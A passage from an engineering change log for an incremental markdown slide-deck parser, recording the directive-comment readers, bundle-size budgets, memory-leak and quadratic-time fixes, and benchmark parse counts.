P0 audit's 3.6 ms for markdown-it's whole parse on another machine; on this one the whole parse is about
5.1 ms, so the model is 7x the whole parse and 3x the block parse it replaces. **The owner restated the target
on 2026-11-05 (D2 on PR #3038) as a ratio: at least 3x markdown-it's block parse on the same machine**, because
an absolute time moves with the machine and a ratio does not. Met at 3.0x (range 2.79-3.11 over five runs).
What is left is structural (one record per markdown-it token, the line index): a leaner tape would buy more,
and the parity test would then have to map it back. The keystroke target (one slide, tens of microseconds) is
met.

**Incremental.** The model keeps its tape slide by slide. `updateDeckModel` re-parses from the break above the
edit and stops at the first break below it that the old parse had at the same shifted line; every other slide's
segment is reused by reference and only moves. Allocating one deck-sized typed array per keystroke cost 32 µs
here, which is why the tape is segmented rather than spliced. An edit in the front matter re-reads the deck. So
does any update where a forward-scanning rule (a manifest with `scansAhead`, today math's `$$`) was TRIED above
the reused tail, in the old parse or the new one: such a rule reads past the break the re-parse starts from,
and math's "no closer ahead" memo carries an answer from one slide into the next. The parser records each line
such a rule is tried on, so this does not depend on a pattern matching the edited lines. The first cut did
use the manifests' `scansAhead` patterns, and the red team broke it twice: a `> $$` in a quote sets the memo
with no line the pattern sees, and a closer with a trailing no-break space is one only `trim()` sees. A deck
with display math therefore re-reads the whole deck for an edit below its first `$$`. Held by a property
(every update equals a full parse of the same text, 2,400 random edits per run per parser, including CRLF and
BOM insertions and spans that lie), its failing arm (the rule not declared as scanning ahead goes red), and
each case the review reproduced, pinned as a regression test.

**The four readers.**

| Reader | Now |
|---|---|
| `lib/core/section-source-split.js` | **moved:** its `hr` lines come from `bodyModel(body).boundaries` instead of a full `md.parse` |
| `lib/core/slide-boundaries.mjs` | **moved:** `parseSlideBoundaries` reads `bodyModel(text).boundaries` and `.leadingEmpty`; every export above it is unchanged. This puts the model in the Studio's startup JavaScript and the lint core, past the route budget (below), which the owner raised for it |
| the Studio deck outline (`deck-outline.ts`) | **moved** with slide-boundaries, which it reads separators through. Its heading sections still tokenize with the boundary parser: `headingSplitPoints` reads inline children, which the model holds from P4 |
| `lib/core/boundary-parser.mjs` | **excluded, by design:** it stays the markdown-it instance for callers that need tokens with inline children (`bake-splits.js`, `slide-class-spans.js`) until P4. The model reads two things from it: the plugins a host switched off, and the entity-destination hook above |

**The route budget, and the owner's call on it.** With slide-boundaries moved, the docs build failed `check-route-budget`: the Studio's
lint core 147.9 KB gzipped against a 139.6 KB ceiling, its eager JavaScript 556.3 against 554.5, and the home
route 286.4 against 281.6. Measured against the same tree with slide-boundaries held (both full docs builds),
the move costs **+8.8 KB** gzipped in the lint core (139.1 to 147.9), **+8.4 KB** in the Studio's eager
JavaScript (547.9 to 556.3) and **+8.3 KB** on the home route (278.1 to 286.4). markdown-it stays in those
bundles (the outline's heading sections and the lint still use it), so nothing offsets the model until P4 lets
the Studio drop markdown-it. Raising a ceiling is the owner's number. Asked with the options (wait for P4, or raise
and move now), the owner chose to raise and move (D1 B on PR #3038, 2026-11-05); the raise landed in its own PR,
each ceiling up by the measured growth rounded to 0.5 KB (docs/route-budget.history.md, 2026-11-05).

Renders do not change: the engine's own split (`splitOnHr`) is untouched, and the moved reader's output is the
same by the parity above. Squadra's M1b and spine S3 can read `lattice-deck` structure from the model now.

## P3 landed: the directive island (2026-11-05)

The first S3 island is in. `lib/core/directive-island.mjs` reads each comment block the model recorded
(`model.directives`, the `html_block`s S1 opened for `<!--`) as an island: its text once, and the directive grammar
(`readDirectiveComment`, lib/core/comment-directive.mjs) over it. `scanMetaSource`
(lib/core/meta-record.mjs) is built on it. That is the reader lint-core's directive views, the class scan and the
editor's "directive above the cursor" (`metaAt`) all go through. The line walk it replaced (`walkComments`, with
its own fence, opener and `-->` regexes) is deleted. So is `parseCommentDirectives` in lib/engine/directives.js, a
`/<!--…-->/g` reader with no production caller; its tests now read through `scanMetaSource`.

**Two texts per island.** `raw` is the comment as the walk quoted it (first line from `<!--`, later lines whole),
so a lint finding quotes the same bytes. `content` is what the grammar reads. It is the engine's text: markdown-it's
token content drops a container's prefix from a block's later lines, so `> <!--` / `> _class: kpi` / `> -->` is a
directive to the engine, and the walk never saw it. The tape does not record where a container prefix ends on each
line, so `unprefixed` re-derives it from the first line's prefix (a quote marker, a list marker's width, or, for a
list item's continuation paragraph, its spaces). The block pass knows the exact offset when it pushes the token
(`blkIndent` and the quote-adjusted `bMarks`), so recording a comment block's content start there would let
`unprefixed` go; that is owed below.

**Folded comments.** The lint has rules whose subject is a comment the engine does NOT read: a record under an
`<img>` line that the HTML block swallows (`meta-in-html-block`), a multi-line record that a blank line in a list
item cuts off (`meta-block-in-container`). The walk listed those because it approximated block structure; the
islands alone dropped them, and four tests in test/unit/authoring/meta-comment-lint.test.js went red. So
`authoredComments` lists them beside the islands, marked `folded`, still from the model: a line-opening `<!--`
inside a range the model calls another HTML block (the new `model.html`) or a plugin block, and a comment block its
container ended before `-->`, extended to its `-->` unless a comment block the engine reads starts first. A folded
comment is listed for the lint and resolves nothing.

**The grammar is not memoized.** A first cut kept each island's answer keyed by its text. The inversion pass measured
190 MB retained after 3,000 keystrokes inside a 30 KB comment; the red team then showed that a SHORT key leaks worse,
because a key sliced from the deck body keeps the whole body alive (528 MB after 3,000 keystrokes in a short note on
a 180 KB deck, against 0.6 MB on `main`). Reading every comment of the gallery costs about 60 µs, so the memo went;
the islands of one model are still kept with that model.

**What the red team broke and this fixes.** One normalization of the source, the one `chunkBoundaryLines` applies,
so a deck with two BOMs no longer splits front matter differently from the boundaries (4 slides against 2, and a lost
`unknown-class` finding). A BOM just after the front matter stays text, as the engine reads it, so the comment under
it is a paragraph. A front-matter closer with text after it (`--- <!-- _class: k -->`) counts lines from its last
`\n`, and a comment on that line belongs to the first slide, as the engine applies it. A quote continued by a `>`
indented four spaces or a tab is still the quote. An exhaustive sweep of 1,274 first, middle and last line container
shapes now has 0 disagreements with the engine.

**What is still approximate.** A multi-line directive VALUE can keep different inner whitespace from the engine's
token content where tabs or a list's continuation indent are involved (`- <!-- _class: a` / `\tb -->` reads `a\n\tb`
where the engine reads `a\n  b`). The key is right in every case found. Comment content from S1, owed below, is the
exact fix.

**Held to.**

| Measure | Result |
|---|---|
| `scanMetaSource` on every tracked `.md` (decks, docs, notes) | 4,306 files, 0 differences from `main` |
| `lintText` on every deck and component doc | 553 files, 0 differences from `main` |
| `npm run identity:check -- --strict` (every shipped deck through the engine of both trees) | 447 decks, 0 differ; lint 31 = 31; 39 stylesheets, 0 differ |
| the engine differential: per slide, the directives `scanMetaSource` reads against `readDirectiveComment` on markdown-it's `html_block`s, over atoms for fences, indented code, HTML blocks, quotes, list items, unclosed comments and breaks | 300,000 random decks in development, 20,000 per unit run: **0** disagreements. The walk this replaced disagreed on 2,825 per 100,000 |

The corpus has none of the shapes the walk got wrong, which is why lint output there did not move. The fuzz finds
them in under 3% of random decks.

**Speed** (`scanMetaSource`, a new string every call as typing produces, median of 7 x 40, three runs, this
machine): **even with `main`**. The gallery was 1.21, 1.23 and 1.31 ms on `main` against 1.27, 1.20 and 1.38 ms here;
data-viz 0.34 to 0.37 ms on both. The comments and the boundaries come from one parse (`slideBoundaryModel` reads
the model from the memo `slideBoundaries` keeps), and each of the model's range lists is now built on its own
first read: the four together had cost 0.44 ms on the gallery. The folded-comment pass spends what the shared
parse saved.

**The lint core's bytes.** The first push failed `check-route-budget`: the Studio's lint core measured 149.0 KB
gzipped against its 148.6 KB ceiling. Raising a ceiling is the owner's number, so the bytes came back instead. The
island was written smaller (one span builder for islands and folded comments, and a forward line scan bounded by the
next island in place of a `-->` search memo and a binary search). The scan the linter reads moved to its own module,
lib/core/meta-scan.mjs (`scanMetaSource`, `directiveKey`, and a `hasMarker` that reads the model), which meta-record
re-exports. lint-core `require`s a whole module namespace, so while it read meta-record, the bundle carried the
editing helpers the Studio uses (`comments`, `fenceRanges`). Measured on the built `esm/lint.js` closure: 149.5 KB
before, 148.8 KB after, against 148.6 KB for `main`'s scan on the same build, with lint output identical on the corpus.

**Two P2 defects the island found, fixed here.**

- **A token's per-kind number was lost when its push grew the tape.** `state.tape[state.pushK(…) * STRIDE + T_AUX] = x`
  reads `state.tape` before `pushK` runs. When the push grows the shared scratch tape, the write lands in the old
  array. Ten sites did this: a comment block's mark, a fence's marker length, an `hr` marker, a heading's level, a
  table cell's alignment and column. It hit one token per growth, so the corpus parity passed and a 10,050-item
  list of comments did not (10,048 of 10,050 comment blocks). Every site now calls `pushAux`, which writes after
  the push.
- **A run of unclosed comments was quadratic.** Each comment block searched for `-->` from its own opener to the end
  of the source, so 20,000 list items each holding `<!-- open` took 5.3 s (markdown-it: 43 ms). The parse now
  keeps its last `-->` search and reuses it while it still answers: 54 ms for the whole scan. Both are pinned in
  docs/src/lib/segno-markdown/deck.test.ts and test/unit/core/directive-island.test.js.

**Also fixed on the way.** `tools/render-identity.mjs` found the workspace libraries to build with
`/^build-[a-z]+-lib\.js$/`, which misses `build-segno-markdown-lib.js`, so since P2 it failed on every tree
before rendering anything. The pattern now admits a hyphen.

`metaAt` (the editor's completion) is slower: it parses the text above the cursor, a string no memo holds, and now
reads its comments from that model. The inversion pass measured 1.61 to 1.98 ms with the cursor at the gallery's
end, and 0.54 to 0.65 ms mid-deck, once per completion request.

**What P3 still owes**, each recorded in followups.d/:

- **`comments()` and its callers.** lib/core/meta-record.mjs `comments(chunk)` still finds `<!--` by `indexOf`
  outside a fence, and the Studio's class editor (docs/src/lib/slide-directives.ts `getClassTokens` /
  `setClassTokens`), lib/core/meta-edit.mjs and `hasMarker` read through it. So on the shapes this phase fixed
  (`<div>` / `<!-- _class: kpi -->` / `</div>`) the class editor shows `kpi` while the lint and completion say no
  class: before, all three agreed, wrongly.
- **Comment content from S1.** Record each comment block's content start when the block pass pushes it, and
  delete `unprefixed`.

- **The front matter, through the register grammar.** `parseFrontMatter` keeps its regex. Moving the engine's
  split onto the model's S0 text changes what a deck that opens with a BOM renders (S0 strips the BOM, so its front
  matter becomes front matter), which is an export-bytes change for the owner to sign off.
- **Fence records and `mermaid-fences.js`.** The Mermaid matcher deliberately finds a fence inside an HTML block,
  which no `fence` token covers, and what it finds is what the export bakes. Moving it is an export-bytes change
  too.
- **lint-core's own comment scans.** About 17 sites in lib/authoring/lint-core.js still find `<!--` by regex or
  `indexOf`, each for its own rule (comment blanking, the track scan, the record checks). They move one at a time,
  each held to lint output on the corpus.

## The outline keeps one deck model (2026-11-05)

The Studio's deck outline (docs/src/lib/deck-outline/deck-outline.ts) now holds the model of its deck body and
updates it per keystroke with `updateDeckModel`, instead of parsing a separators-bounded region from nothing. A full
build reads the model from the memo `slideBoundaries` keeps (`slideBoundaryModel`), so the outline and the preview
share that parse. The region logic and the unit ids are unchanged: the index still keeps every unit outside the
region around the edit, and only when every separator outside it survived at its shifted character range. An edit
whose region holds a forward-scanning line (`LOOKAHEAD_LINE`, math's `$$`) still rebuilds the units, as it always
has, but from the model just updated, so it parses nothing from nothing. The model no longer needs that check (it
re-reads the deck itself in that case); the ids do, because a rebuild gives a changed slide a fresh id and Fuoco's
focus sync keys on ids. A first cut dropped the check, and the maker-checker pass found it carrying old ids across
`$$` edits where `main` gave fresh ones (about 1,250 divergences per 15,000 random edit sequences, none a wrong-slide
move). With the check back, an old-against-new differential over about 19,000 edit steps agrees on every id except
two decks that open with two BOMs, where `main` normalized twice and split a slide the engine does not.

| Per keystroke in the gallery's middle slide, with the editor's span | Before | After |
|---|---|---|
| deck-model parses from nothing (`deckModelStats.full`) | 1 (the region) | **0** |
| incremental model updates (`deckModelStats.incremental`) | 0 | 1 |
| wall time, flat strings, inside the vitest harness | 104-117 µs | 199-233 µs |

The time is the honest cost: an update keeps the whole deck's model current (about 50 µs in plain Node; this harness
runs slower), where the region parse read one slide and threw it away. It buys the model the next reader needs:
the follow-up is for the Studio's other boundary readers (the preview's `slideBoundaries`, the lint) to read the
model the outline holds instead of missing the memo on every keystroke, which is where the parses per keystroke
actually go. `normalizeSourceText` and the engine's `normalizeSource` return the string unscanned when it holds no
`\r` and no BOM, which the update made visible (two `replace` calls cost about 50 µs on the gallery with nothing to
fold).

Held by the outline's property (every incremental index equals a full build of the same text, 400 runs per unit run
and 3 x 3,000 in development), its failing arm, and two counterexamples pinned from a rejected shortcut that compared
the kept separators by line number instead of character range.

## P3 islands: comment content, the directive editors, the track scan (2026-11-05)

Three of the islands §P3 landed left behind now read the model. Two remain, both owed to the owner, and the lint
scans past the track rule are still their own.

**Comment content comes from S1.** The block pass records a multi-line comment block's content when it pushes the
block inside a container (`state.level > 0`): markdown-it's `getLines(startLine, nextLine, blkIndent, true)`, which
`State.getLines` in docs/src/lib/segno-markdown/block.ts reproduces, over the parse's own line marks (the quote's
adjusted `bMarks`, `bsCount` for tabs). `DeckModel.blockContent(range)` reads it, and `directiveIslands` uses it as an
island's `content`. `unprefixed`, which re-derived the prefix from the first line, is deleted. That fixes the value
whitespace §P3 landed listed as approximate: `- <!-- _class: a` / `\tb -->` now reads `a\n  b`, as the engine does.
Top-level and single-line blocks record nothing; their content is their lines. Pinned in
test/unit/core/directive-island.test.js (four tab and container shapes against markdown-it, and four new fuzz atoms
over the 20,000-deck differential); the test fails on the heuristic.

**The directive editors read comment blocks.** `commentBlocks(chunk)` (lib/core/meta-record.mjs) lists the comments
inside the model's closed comment blocks, with offsets mapped back to `chunk` through S0 (a BOM, `\r\n`). `readMetaField`
(lib/core/meta-edit.mjs), and through it the Studio's class editor (`getClassTokens` / `setClassTokens`), and the
asset rename read it. So on `<div>` / `<!-- _class: kpi -->` / `</div>` the class editor, the lint and the render now
all say no class, where the editor said `kpi`. `comments()` keeps its text scan on purpose: it is the notes channel's
reader (the speaker note, `describe:`, `say:`), and the engine's notes reader (lib/authoring/notes-core.js
`liveCommentOpeners`) takes a comment from an `html_inline` token as well as from a block, so a note mid-line is a note.
`hasMarker` already read the model.

**The track rule reads the scan.** `liveTrackDirective` (lib/authoring/lint-core.js) was a line model of CommonMark
that aimed to be a SUBSET of the engine after ten review rounds falsified each better model: it declined every line it
could not model. It now reads `slideMetaComments`, so it agrees with the engine instead. On the rule's own generated
fuzz (23,955 shapes the engine applies degenerately), it declined 21,523 and now declines 221, every one a shape where
the engine opens a second slide that is not a `topic`, where the rule rightly passes. False warnings stay at 0. The
three "KNOWN RESIDUAL" tests that pinned the silence now pin the warning, and about 230 lines of scanner, regex and
docblock are gone (lint-core.js: 28 lines in, 255 out).

| Held to | Result |
|---|---|
| `npm run identity:check -- --strict` | 447 decks, 0 differ; lint 31 = 31; 39 stylesheets, 0 differ |
| test/unit/core/meta-record-corpus.test.js (every key on every tracked `.md`) | green |
| the engine differential (20,000 random decks, now with tab and container content atoms) | 0 disagreements |
| the track rule's fuzz against `render()` | 0 false warnings; silence 21,523 to 221 |

**What the checker found, and the fixes.** An independent checker held the S1 content to markdown-it over about
160,000 comment blocks with 0 differences, and found three things.

- **A leak.** The first cut stored `getLines`' string, which V8 keeps as a chain of slices of the whole parse source.
  An incremental model keeps a segment across many keystrokes, and the boundary memo now chains models (§The Studio's
  readers), so each slide with a quoted multi-line comment pinned a past keystroke's body: 111.5 MB after 3,000
  keystrokes on a 130 KB deck, through the preview's reader. S1 now records offsets (per line, where its content starts
  and any tab padding) and `blockContent` rebuilds the string from the model's own body: 7.6 MB on the same run.
  Pinned in test/unit/core/directive-island.test.js.
- **A false doc claim.** `commentBlocks` listed each comment inside a block, so `<!-- _class: kpi --> tail` showed `kpi`
  in the class editor while the engine, which reads the block's whole content, applies nothing. A block now counts
  only when it is one whole comment. One shape is still not exact and is written down at `commentBlocks`: a multi-line
  comment inside a blockquote, whose body still carries the `> ` prefixes, so the editor's key probe misses it.
- **Two geometries.** On a source with a leading BOM or a lone `\r`, the lint's chunk split and the scan numbered
  slides apart (a BOM also hid the front matter from the split), so rule 12 read another slide. `lintTextWith` now
  drops a leading BOM and folds a lone `\r` to `\n` first, which no tracked file has, so the corpus is unchanged.

**Still owed, and why.** *(Superseded 2026-11-16: every item below is closed or owned elsewhere; see §The last P3
islands.)*

- **The front matter, through the register grammar**, and **the Mermaid fence matcher.** Each changes the bytes an
  export bakes (a BOM-led deck's front matter; a fence inside an HTML block), so each waits for the owner's sign-off on
  dark and light renders. Neither was started.
  *(2026-11-15: the front matter's SPLIT moved onto one hand-written reader, the front-matter island
  (lib/core/front-matter-fence.mjs and front-matter-keys.mjs, joined in front-matter-island.mjs), and it moved no export
  bytes on a tracked deck: the engine's door has stripped a BOM since #1357, so the island reads the S0 text the engine
  already read. The register GRAMMAR named here was not built: the island is a regex fence and a line loop, not a
  Segno-generated parser, and whether one should replace it is open for the owner
  (followups.d/3042-p2-front-matter-register-grammar.md). 2026-11-13-squadra-replaces-lint-core.md §11.)*
  *(2026-11-16: the register grammar landed, a Segno grammar for the fence and each line plus a driver for where a block
  scalar's body ends, the one rule no context-free grammar can state. 2026-11-13-squadra-replaces-lint-core.md §11,
  "The register grammar landed".)*
- **lint-core's other comment scans.** About sixteen sites still find `<!--` by regex or `indexOf`. Some read the
  RENDERED body (`withoutHtmlComments`, the unterminated-comment rule), where a browser's comment rules, inline
  comments included, are the right model, so they are not islands. The rest each need their own look, one at a time,
  held to lint output on the corpus.

## The Studio's readers derive, not parse (2026-11-05)

The boundary memo (lib/core/slide-boundaries.mjs) keyed six strings and, on a miss, parsed the new one from nothing. A
keystroke made two readers miss: the lint's body (`chunkBoundaryLines`, through `scanMetaSource`) and the preview's
`editorSample`, which StudioShell rebuilds from trimmed chunks. With a deriver installed, a miss now derives the model from the nearest
entry it holds (`derivedModel`): `diffSpan` against each entry, and `updateDeckModel` from the one with the smallest span, which
re-reads one slide and splices. When even the nearest span covers more than half the text, there is nothing to keep
and it parses from nothing.

| Per keystroke in the gallery's middle slide | Before | After |
|---|---|---|
| deck-model parses from nothing (`deckModelStats.full`), lint + preview | 2 | **0** |
| incremental updates (`deckModelStats.incremental`) | 0 | 2 |
| the outline's index, the lint scan and the preview sample, together, in vitest | 2 full + 1 incremental | 0 full + 3 incremental |
| wall time, `scanMetaSource` + the preview's `slideBoundaries`, median of 7 x 40, plain Node | 1.69 ms | **1.17 ms** |

`npm run bench` carries the count as the edit tier's `parses` column (test/benchmark/engine-bench.mjs
`boundaryKeystrokes`), blessed in baseline.json and gated by `bench:check` like `typesets`: a rise is a regression.

| edit tier, parses from nothing per keystroke | Before | After |
|---|---|---|
| normal (jargon) | 2 | 0 |
| charts | 2 | 0 |
| hub-spoke (gallery + tiered x3) | 2 | 0 |
| math | 2 | **2** |

**The math deck still parses from nothing**, by the model's own rule: `updateDeckModel` rebuilds whenever a
forward-scanning block rule (math's `$$`) was tried above the tail it would reuse, because that rule reads past a
break and its "no closer ahead" memo carries from one slide into the next (§P2 landed). Splicing past it needs the
rule's reach recorded per slide; that is followups.d/3042-p2-segno-math-decks-still-parse.md. The bench's `ms`
columns moved by up to 37% on columns this change does not touch, on a shared machine, so the timings above are
commentary and the counts are the gate.

**Not installed in the browser yet, for its bytes.** The deriver is `updateDeckModel` plus `diffSpan`. Imported by
slide-boundaries, it put the Studio's lint core 1.1 KB gzipped over its ceiling on the first push (`lintCoreGz`, 149.4 KB
against 148.6 KB). So it is injected instead (lib/core/slide-boundaries.mjs `setBoundaryDeriver`, with
`deriveFromNearest` in lib/core/deck-model.mjs, which a bundle that never calls it tree-shakes away). *(Corrected
2026-11-06: this paragraph said both readers run inside the engine's esm bundles. They do not; see the next section.)*

**Why three updates and not one.** The outline's body and the lint's body are different strings: the Studio's
front-matter reader (docs/src/lib/front-matter.ts `FM_RE`) swallows the blank lines after the closing `---`, and the
engine's split keeps them in the body, so the two models' line numbers differ by those lines. A first cut handed the
outline's model to the memo; it helped only a deck with no front matter, so it went. Sharing one model needs one
front-matter split. (followups.d/3042-p3-outline-front-matter-after-a-bom.md was the BOM half of that and is closed, §The last P3 islands; the blank lines
the Studio's block swallows still differ.) The preview's sample is a
third string by design.

Held by a differential in test/unit/core/slide-boundaries.test.js: a random walk of 1,000 edits over corpus-shaped
atoms (fences, math, quotes, multi-line comments in containers, link definitions, setext lines), each model the memo
derives compared with a parse from nothing on every view (boundaries, leading-empty, the five range lists, S1's comment
content). It fails when the derived model is the stale one. The keystroke count is pinned in
docs/src/lib/deck-outline/deck-outline.test.ts.

## The editors install the deriver, and the class editor stops parsing every slide (2026-11-06)

**Where the readers really run.** The browser has two copies of lib/core/slide-boundaries.mjs, not one:

| Copy | Its readers | The deriver |
|---|---|---|
| the editor app's (Vite): docs/src/lib/deck-outline/deck-outline.ts, docs/src/lib/deck-lint.ts | the outline, the slide split, the preview's sample (the class editor's `commentBlocks` builds its models through `deckModel`, not this reader, so its fix is the memo below) | **installed** by deck-outline.ts at import. Only the editors load that module (the Studio at startup, the Playground through playground-engine.ts), so the homepage hero, which renders through single-slide-render.ts, pays nothing |
| the lint core's (esm/lint.js) | the lint's comment scan | not installed, **by the owner's decision (2026-11-06): leave the lint as it is.** The lint keeps its own copy of the boundary parser by design (tools/build-playground.js, `assertLintParserIsolated`: the lint narrows its rules to the deck's plugins), so it would need its own copy of the deriver and about 1.1 KB against `lintCoreGz`; it parses the deck once per keystroke (about 1 ms) instead |

**What a real Studio keystroke cost.** Counted in a browser: the dev server, Chromium, the Studio's starter deck
(7 slides), 10 characters typed mid-deck, reading the app's own `deckModelStats` through the module's URL:

| | full parses per keystroke |
|---|---|
| main after #3043, deriver off | 61.4 |
| deriver installed | 59.5 |
| deriver installed, `commentBlocks` remembered | **1.1** |

594 of the 595 parses came from `commentBlocks` (lib/core/meta-record.mjs), which #3043 added for the directive editors:
the class editor's `readClassDirective` calls it through `readMetaField` for every slide, about eight times per slide per
keystroke, and each call parsed its slide from nothing. The text scan it replaced parsed nothing, so **#3043 made it, and
this fixes it** (HARD RULE #18). `commentBlocks` now keeps each text's records (frozen) and drops them all when
`deckParser()` returns a new parser, which is when the rules change; a keystroke changes one slide, so one slide is
parsed. The 1.1 left is that slide.

**The bench now covers it.** The edit tier's `boundaryKeystrokes` also runs the class editor's read, once per slide
per keystroke (the Studio runs it about eight times). `parses/key`, same machine:

| dataset | before | after |
|---|---|---|
| normal (jargon) | 58.0 | 1.0 |
| charts | 29.0 | 1.0 |
| math | 18.0 | 3.0 |
| hub-spoke (gallery + tiered x3) | 17.0 | 1.0 |

`baseline.json` is re-blessed with the wider scenario. The math row's extra 2 is the `$$` limit
(followups.d/3042-p2-segno-math-decks-still-parse.md).

## `until` searches are remembered across parses (2026-11-07)

A halting grammar's parse starts at a caller's offset, so its caller reads the same text many times: the HTML
reader asks `cdata` once per `<![CDATA[`. An `until` that missed searched to the end on every call, so an
unterminated CDATA flood in foreign content was quadratic (about 15,000 characters searched per input character at
420 KB; 11.6 s through R3 at 3.4 MB). Codegen now gives each `until` needle of a halting grammar `ux_<k>(from)`,
with the same reuse rule as `nx_<code>`, and keeps it across parses while the input is the same text (compared by
value, so a copy keeps it); a different text resets it. `nx_<code>` is unchanged and still resets per parse. A grammar
without stops generates exactly as before. The same CDATA input now covers 2.6 times its length through R3.

## The last P3 islands, and math decks splice (2026-11-16)

**Where each P3 island went.** §P3 islands left four readers on their own scans. None is left on this pipeline's
list:

| Reader | Where it went |
|---|---|
| The Mermaid fence matcher (`mermaid-fences.js`) | Deleted by the plugin contract's D2 slice 3 and 4: every reader of a plugin's fences reads the engine's own block parse, `pluginFences` (lib/core/plugin-fences.mjs; engineering/decisions/2026-11-06-plugin-patterns.md §4). That parse is markdown-it as the engine configures it, so it is the engine's answer, not an approximation of it; it moves onto the model when P7 removes markdown-it |
| `comments()`, the notes channel's reader (lib/core/meta-record.mjs) | **Moved here, below** |
| `parseFrontMatter` | The front-matter island (PR #3228, landed 2026-11-16; engineering/decisions/2026-11-13-squadra-replaces-lint-core.md §11), and the register grammar under it (lib/core/front-matter-grammar.js, this PR; §11 "The register grammar landed") |
| lint-core's ~16 comment scans | Out of this pipeline: Squadra deletes lint-core.js (followups.d/3194-p1-squadra-replaces-lint-core.md, §8 "lint-core.js is gone") |

followups.d/3042-p1-segno-p3-the-remaining-islands.md is deleted with this change.

**`comments()` reads the deck model.** It was a text scan that skipped `fenceRanges` (lib/core/fence-ranges.mjs, a
fence scan of its own). It now takes each `<!--` by the block the model says holds it:

- inside an HTML block (a comment block, or a `<div>` block it folds into): a comment, closed by the first `-->` after
  it, as the block renders raw;
- inside a leaf (a paragraph, a heading): a comment only if its `-->` is in the same leaf, because markdown-it's
  `html_inline` reads only the leaf's own text;
- inside a table row: markdown-it's own answer, because where a cell ends is the table rule's split (escaped pipes, and
  cells past the header's count dropped), and a cell has no line range in the model. Only a slide with an opener on a
  table row pays for that parse;
- anywhere else: text. That is a fenced or indented code block, a plugin block (a `$$` equation), the front matter
  and a link reference definition.

So four shapes the fence scan got wrong now agree with the engine: a comment in a `$$` block or an indented code block
is code; a fence inside a `<div>` block is HTML, so the comment in it is a note; an unclosed `<!--` in a fence no
longer pairs with the next note's `-->` and swallows it; an inline opener no longer closes two paragraphs down.
Inside a leaf, inline structure is S2's (P4): an opener inside a code span still counts, as it did before.

`comments()` and `commentBlocks` share one memo: each text's records, and the model of the LAST text read, so a slide
both editors read (the class editor and the notes editor, on the slide being typed in) is parsed once per keystroke,
not once per reader, and the memo holds records, not tapes. The scan remembers the last `-->` it found, so a run of
openers whose closers lie past their own paragraph costs one search, not one each (the checker's
`'p <!--\n\n'.repeat(40000) + '-->'` took 15 s on the first cut; it is now a counted test in
test/unit/core/meta-record.test.js).

| Held to | Result |
|---|---|
| test/unit/core/comments-model.test.js: 4,000 seeded decks (seed 3042) against markdown-it's `html_block` / `html_inline` tokens, the rule notes-core's `liveCommentOpeners` reads notes by | 0 disagreements; the fence scan fails it and the shape tests |
| The checker's own fuzz: HTML block types 1-7, lazy continuation, nested quotes, tab code, CRLF and BOM, 140,000 decks over seeds 1-5 | 0 disagreements |
| `npm run identity:check -- --strict` | 0 renders differ; the reader is Studio-only, so no export byte moves |
| The Studio's own suites (`docs/src/components/studio`, slide-directives) | 331 files, 4,672 tests green |

**The Studio reads front matter under a BOM (followups.d/3042-p3-outline-front-matter-after-a-bom.md, closed).** The engine drops a leading BOM before it
looks for front matter (S0), so `\uFEFF---` / `theme: x` / `---` is the deck's settings. The Studio's reader
(docs/src/lib/front-matter.ts `FM_RE`) did not skip it, so the outline listed `theme: x` as a slide and every
front-matter control read nothing. `FM_RE` now takes the BOM as part of the block, and the writers keep it where it was:
a line splice leaves it alone, a block that empties keeps it, a new block goes after it, and the block writers
(`setFrontMatterBlock`, `setFrontMatterAcronyms`) put it back in front, never into the body as text. The outline
(docs/src/lib/deck-outline/deck-outline.ts `bodyStartOf`) also starts the body past a BOM when there is no front
matter, so `\uFEFF---` is a break there as it is to the engine. Pinned in docs/src/lib/front-matter.test.ts and
docs/src/lib/deck-outline/deck-outline.test.ts (each against `splitSourceToSections`). The other ways the Studio's fence
is laxer than the engine's (trailing spaces after `---`, CRLF) are the fence copies PR #3228 lists
(followups.d/3042-p3-front-matter-fence-copies.md).

**Math decks splice (followups.d/3042-p2-segno-math-decks-still-parse.md, closed).** `updateDeckModel` parsed the deck from nothing whenever a
`scansAhead` rule (math's `$$`) had been tried above the reused tail, because such a rule reads past a break and its
"no closer ahead" memo carries from one slide into the next. Both risks are narrower than "tried". The rule's
contract, which math keeps, is that a try reads no line past the block it opens, and a try that declines after
reading ahead writes its memo. A block ends before the next top-level break, so a try that left no memo cannot reach
the edit from above or the tail from the re-read slides. Only a held memo can. So the block pass now records where a
memo was first held (`memoAt`, asked through the new `memoHeld` option; lib/plugins/state-facade.mjs `memoHeld`
answers for the plugin facades), each segment keeps it, and the update rebuilds only when a memo is held at the
restart or the reused tail's start in the old parse, or at the stop in the new one. A host that passes no `memoHeld`
gets the old rule exactly: every try counts as holding one.

| `npm run bench`, edit tier, same machine | parses/key | bounds ms/key | meta ms/key | ms/key |
|---|---|---|---|---|
| math, before | 3.0 | 0.71 | 0.49 | 26.12 |
| math, after | **1.0** | 0.39 | 0.20 | 20.77 |

The math row now reads what every other row reads; the `$$` limit's extra 2 is gone. The milliseconds are commentary
on a shared machine; the counts are the gate, and baseline.json is re-blessed with them.

**The 1.0 left on every row is the edit's own work, not a parse of the deck.** followups.d/3042-p2-segno-math-decks-still-parse.md asked for 0, written
when the column counted only the deck readers; on 2026-11-06 the bench added the class editor's read (§The editors install
the deriver: "The 1.1 left is that slide"). That read asks `commentBlocks(chunk)` for each slide, and the one chunk a
keystroke changes is a text it has not seen, so it is parsed. Three things show it is necessary and minimal:

- **It reads only the edited slide.** Two new edit-tier counts say so on every dataset: `deck parses/key`, parses from
  nothing of a text holding more than one slide, reads **0.0**; `extra lines/key`, lines those parses read past the
  edited slide's own, reads **0.0**. Both are gated like `parses` (a rise is a regression).
- **Nothing could be reused.** A chunk is one slide, and the model's splice unit is one slide: `updateDeckModel` from the
  slide's previous text would restart at that slide's first line and re-read every line of it, the same lines, counted as
  "incremental" instead. Deriving it would move the counter, not the work.
- **The deck readers' model of that slide is not its answer.** The deck model reads the slide in the deck's context (a `$$`
  memo held above it, a block running from a slide before); the class editor reads the chunk alone, as its writer edits it.
  The two can differ, so one cannot stand in for the other without a second rule, which this pipeline does not add.

| edit tier, per keystroke | parses | deck parses | extra lines |
|---|---|---|---|
| math, before (the old splice rule put back) | 3.0 | 2.0 | 264.0 |
| every dataset, after | 1.0 (0.0 on the comment-free div deck) | **0.0** | **0.0** |

The "before" row is also the gate's failing arm: with the old rule restored, `npm run bench:check` reports
`edit · math … REGRESSION (more parses from nothing)`.

So the precise metric the follow-up meant is `deck parses/key` = 0, and every row meets it.

Held by two tests in test/unit/core/deck-model.test.js: a seeded walk (seed 3042) of 3,000 edits over math-shaped
